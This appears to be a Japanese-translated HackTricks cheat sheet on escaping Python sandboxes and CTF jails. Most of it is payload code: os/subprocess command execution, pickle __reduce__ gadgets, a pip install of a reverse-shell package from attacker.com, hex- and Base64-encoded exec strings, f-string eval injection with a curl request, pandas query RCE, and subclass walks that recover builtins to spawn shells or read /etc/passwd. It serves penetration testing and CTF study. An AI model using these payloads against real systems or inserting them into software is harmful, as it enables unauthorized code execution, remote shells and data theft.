# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Pythonサンドボックスを回避する

{{#include ../../../banners/hacktricks-training.md}}

Pythonサンドボックスの保護を回避して任意のコマンドを実行するためのテクニックをいくつか紹介します。<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>コマンド実行に使えるライブラリ

まず確認すべきなのは、すでにインポート済みのライブラリを使ってコードを直接実行できるか、あるいは次のようなライブラリをインポートできるかどうかです。

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

_**open**_ 関数と _**read**_ 関数は、Pythonサンドボックス内の**ファイルを読み取る**のに、また**コードを書き込む**のに役立つことを覚えておきましょう。そのコードを**実行**して、サンドボックスを**回避**できます。

> [!CAUTION] > **Python 2のinput()** 関数では、プログラムがクラッシュする前にPythonコードを実行できます。

Pythonはまず**カレントディレクトリからライブラリを読み込もうとします**（次のコマンドで、Pythonがモジュールをどこから読み込むかを表示できます）：`python3 -c 'import sys; print(sys.path)'`

![Pythonサンドボックスを回避する - コマンド実行に使えるライブラリ：Pythonはまずカレントディレクトリからライブラリを読み込もうとします（次のコマンドで、Pythonがモジュールをどこから読み込むかを表示できます...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>標準インストール済みのPythonパッケージでpickleサンドボックスを回避する

### <span class="translation-source-anchor" id="default-packages"></span>標準パッケージ

**プリインストール済みパッケージの一覧**はこちらで確認できます：[https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
pickleを使うと、システムにインストールされている**任意のライブラリをPython環境にインポート**できることに注意してください。\
たとえば、次のpickleを読み込むと、pipライブラリがインポートされ、利用できるようになります。

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

pickleの仕組みについて詳しくは、こちらをご覧ください：[https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/)。<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>pipパッケージ

**@isHaacK**が共有したテクニック

`pip`または`pip.main()`を利用できる場合は、任意のパッケージをインストールし、次の呼び出しでリバースシェルを取得できます。

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

リバースシェルを作成するパッケージはこちらからダウンロードできます。使用する前に、**解凍し、`setup.py`を変更して、リバースシェル用のIPアドレスを設定してください**。

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> このパッケージは`Reverse`という名前です。ただし、リバースシェルを終了するとインストールの残りの処理が失敗するよう特別に作られているため、終了時に**サーバーへ余計なPythonパッケージがインストールされたままになることはありません**。

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Python式評価の確認プローブ

入力がPython式として評価されているように見える場合、無害な`str()`の呼び出しを使うと、結果がそのまま返されているのではなく実行されていることを確認できます。インジェクションの状況に応じて、引用符を調整してください。<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

このプローブだけを根拠に、任意の文やOSコマンドを実行できると判断しないでください。入力先で使えるのは、制限された式言語だけかもしれません。

関連するWebの侵入経路：[サーバーサイドテンプレートインジェクション](../../../pentesting-web/ssti-server-side-template-injection/README.md)と[デシリアライゼーション](../../../pentesting-web/deserialization/README.md)。

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Pythonコードの評価

> [!WARNING]
> execでは複数行の文字列や「;」を使えますが、evalでは使えない点に注意してください（ウォルラス演算子を確認してください）。

特定の文字が禁止されている場合は、**16進数／8進数／Base64**表現を使って制限を**回避**できます。

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>f文字列の再評価を利用したシンク

よくある別の脆弱性は、**攻撃者が制御するデータを文字列に挿入し、その文字列をf文字列として評価する**ことです。これはJinja/SSTIとは**異なります**。Pythonインタープリター自体が、2回目の評価時に`{...}`内に置かれた内容を実行します。<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

波括弧、引用符、ドット、アンダースコア、括弧が許可されている場合、通常は次のようなペイロードでコマンドを実行できます。

```python
{__import__("os").popen("id").read()}
```

スペースやシェルのメタ文字がフィルタリングされる場合は、コマンドをBase64で包み、式の中でデコードします。

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

調査に役立つパターン：

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- ユーザーデータを使ってテンプレートを組み立て、その再構築された文字列に対して`eval`、`exec`、または`compile`を呼び出すコード
- 正規表現で文字を検証しながら、`{}`と引用符は許可しているXML/JSONハンドラー

シンクが`request.data`から生のXML/バイト列を解析するFlaskエンドポイントの背後にある場合は、`curl -d`のデフォルトが`application/x-www-form-urlencoded`であり、その結果`request.data`が空になることに注意してください。代わりに**フォーム以外**のContent-Typeを使用します。

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Pythonコードを評価できるその他のライブラリ

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

PDF生成ツールでの、実際のサンドボックス化された評価器からの脱出事例も参照してください。

- ReportLab/xhtml2pdfの三重角括弧[[[...]]]式評価 → RCE（CVE-2023-33733）。rl_safe_evalを悪用し、評価対象の属性（例：フォントの色）から function.__globals__ と os.system にアクセスして、レンダリングを安定させるために有効な値を返します。<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>演算子と手短なテクニック

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>構造的パターンマッチングによる暗黙の属性読み取り

Python 3.10以降では、クラスパターンはまず`isinstance(subject, Class)`を確認します。位置パターンの場合、Pythonは`Class.__match_args__`を介して位置を対応付け、内部で対象からそれらの属性を読み取ります。<sup>[[18]](#references)</sup>

`ast.Attribute`の読み取りや`getattr()`の呼び出しだけを拒否するASTフィルターでは、この`ast.MatchClass`経路を見落とす可能性があります。これには`match/case`が許可されており、かつ`__match_args__`を変更できる一致対象のクラスが必要です。検査対象のオブジェクトが同じ制限を適用するプロキシでラップされている場合は、回避策にはなりません。<sup>[[17]](#references)</sup>

たとえば、公開されている組み込み関数に`__build_class__`がなくても、`namedtuple()`で変更可能なクラスを用意できます。dunder文字列のリテラルがフィルタリングされる場合は、実行時に名前を組み立てます。以下のパターンは、送信された属性構文を通じて読み取ることなく`__reduce_ex__`を取得します。報告されたサンドボックスでは、プロトコル4を使うと、再構築レシピの最初の要素として本物のPython関数`copyreg.__newobj__`が得られました。<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

2つ目のクラスパターンは、`__globals__`を読み取る前に、その本物の関数に一致する必要があります。報告されている`_safe_type()`の置き換えは、`type(lambda: None)`に対して**変更可能な関数型プロキシ**を返し、それでも関数のインスタンスチェックを通過しました。この安全でないプロキシの挙動があって初めて、次の処理で元の`__builtins__`辞書とその`__import__`エントリを取り出せます。本物の不変な関数型は、この方法では変更できません。その後のインポートおよびコマンド実行のプリミティブについては、[組み込み機能の復元](#builtins)を参照してください。<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>エンコーディングを利用した保護の回避（UTF-7）

[**この解説記事**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)では、見かけ上のサンドボックス内で任意のPythonコードを読み込み、実行するためにUFT-7を使用しています。<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

`raw_unicode_escape`や`unicode_escape`など、ほかのエンコーディングを使って回避することも可能です。

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>呼び出しを使わないPython実行

**呼び出しを行えない**Python jail内にいる場合でも、任意の**関数やコード**、**コマンド**を実行する方法はいくつかあります。

### <span class="translation-source-anchor" id="rce-with-decorators"></span>[デコレーター](https://docs.python.org/3/glossary.html#term-decorator)によるRCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>オブジェクトの作成とオーバーロードによるRCE

**クラスを宣言**し、そのクラスの**オブジェクトを作成**できるなら、**さまざまなメソッドを書き換えたり上書きしたり**して、**呼び出される**ようにし、**直接呼び出す**必要なく、**実行される**ようにできます。

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>カスタムクラスによるRCE

一部の**クラスメソッド**（_既存のクラスメソッドを上書きするか、新しいクラスを作成する_）を変更して、直接呼び出すことなく**呼び出された**ときに**任意のコードを実行**させることができます。

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>[メタクラス](https://docs.python.org/3/reference/datamodel.html#metaclasses)を使ったオブジェクトの作成

メタクラスの重要な機能は、対象クラスをメタクラスとして新しいクラスを作ることで、コンストラクターを直接呼び出さずに**クラスのインスタンスを作成できる**ことです。<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>例外を使ったオブジェクトの作成

**例外が発生する**と、コンストラクターを直接呼び出さなくても**Exception**のオブジェクトが**作成されます**（これは [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)の手法です）。

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>その他のRCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>builtinsのhelpとlicenseを使ったファイルの読み取り

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>組み込み機能

- [**Python 2の組み込み関数**](https://docs.python.org/2/library/functions.html)
- [**Python 3の組み込み関数**](https://docs.python.org/3/library/functions.html)

**`__builtins__`** オブジェクトにアクセスできれば、ライブラリをインポートできます（最後のセクションで示した別の文字列表現もここで使用できることに注目してください）。

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Builtinsなし

`__builtins__`がない場合、何もインポートできず、ファイルの読み書きすらできません。**すべてのグローバル関数**（`open`、`import`、`print`など）が**読み込まれていない**ためです。\
ただし、**Pythonはデフォルトで多数のモジュールをメモリにインポートします**。これらのモジュールは無害に見えるかもしれませんが、その中には**危険な機能もインポートしている**ものがあり、それを利用すれば**任意のコード実行**さえ可能です。<sup>[[4]](#references)[[5]](#references)</sup>

以下の例では、読み込まれている「**無害な**」モジュールを**悪用**して、その内部にある**危険な** **機能**に**アクセス**する方法を確認できます。

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**以下に、より大きな関数を示します**](#recursive-search-of-builtins-globals)。これを使って、**builtins**を見つけられる数十、あるいは**数百**の**場所**を探せます。

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python2とPython3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Builtinsのペイロード

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>グローバルとローカル

**`globals`** と **`locals`** を確認するのは、何にアクセスできるかを把握するよい方法です。

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**以下に、より大きな関数を示します**](#recursive-search-of-builtins-globals)。これを使って、**globals**を見つけられる数十、あるいは**数百**の**場所**を探せます。

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>任意コード実行の発見

ここでは、**読み込まれている、より危険な機能を簡単に見つける方法**を説明し、より信頼性の高いエクスプロイトを提案します。

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>回避策を使ったサブクラスへのアクセス

この手法で特に重要なのは、**基底クラスのサブクラスにアクセスできること**です。前の例では`''.__class__.__base__.__subclasses__()`を使っていましたが、**ほかにも方法があります**。

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
().__class__.__class__.__subclasses__(().__class__.__class__)[0].register.__builtins__["breakpoint"]() # From https://github.com/salvatore-abello/python-ctf-cheatsheet/tree/main/pyjails#no-builtins-no-mro-single-exec

#If attr is present you can access everything as a string
# This is common in Django (and Jinja) environments
(''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')()|attr('__getitem__')(132)|attr('__init__')|attr('__globals__')|attr('__getitem__')('popen'))('cat+flag.txt').read()
(''|attr('\x5f\x5fclass\x5f\x5f')|attr('\x5f\x5fmro\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')(1)|attr('\x5f\x5fsubclasses\x5f\x5f')()|attr('\x5f\x5fgetitem\x5f\x5f')(132)|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('popen'))('cat+flag.txt').read()
```

### <span class="translation-source-anchor" id="finding-dangerous-libraries-loaded"></span>読み込まれている危険なライブラリを見つける

たとえば、**`sys`** ライブラリを使えば**任意のライブラリをインポートできる**ことがわかっているなら、その内部でsysをインポートしている**読み込み済みモジュール**をすべて検索できます。

```python
[ x.__name__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "sys" in x.__init__.__globals__ ]
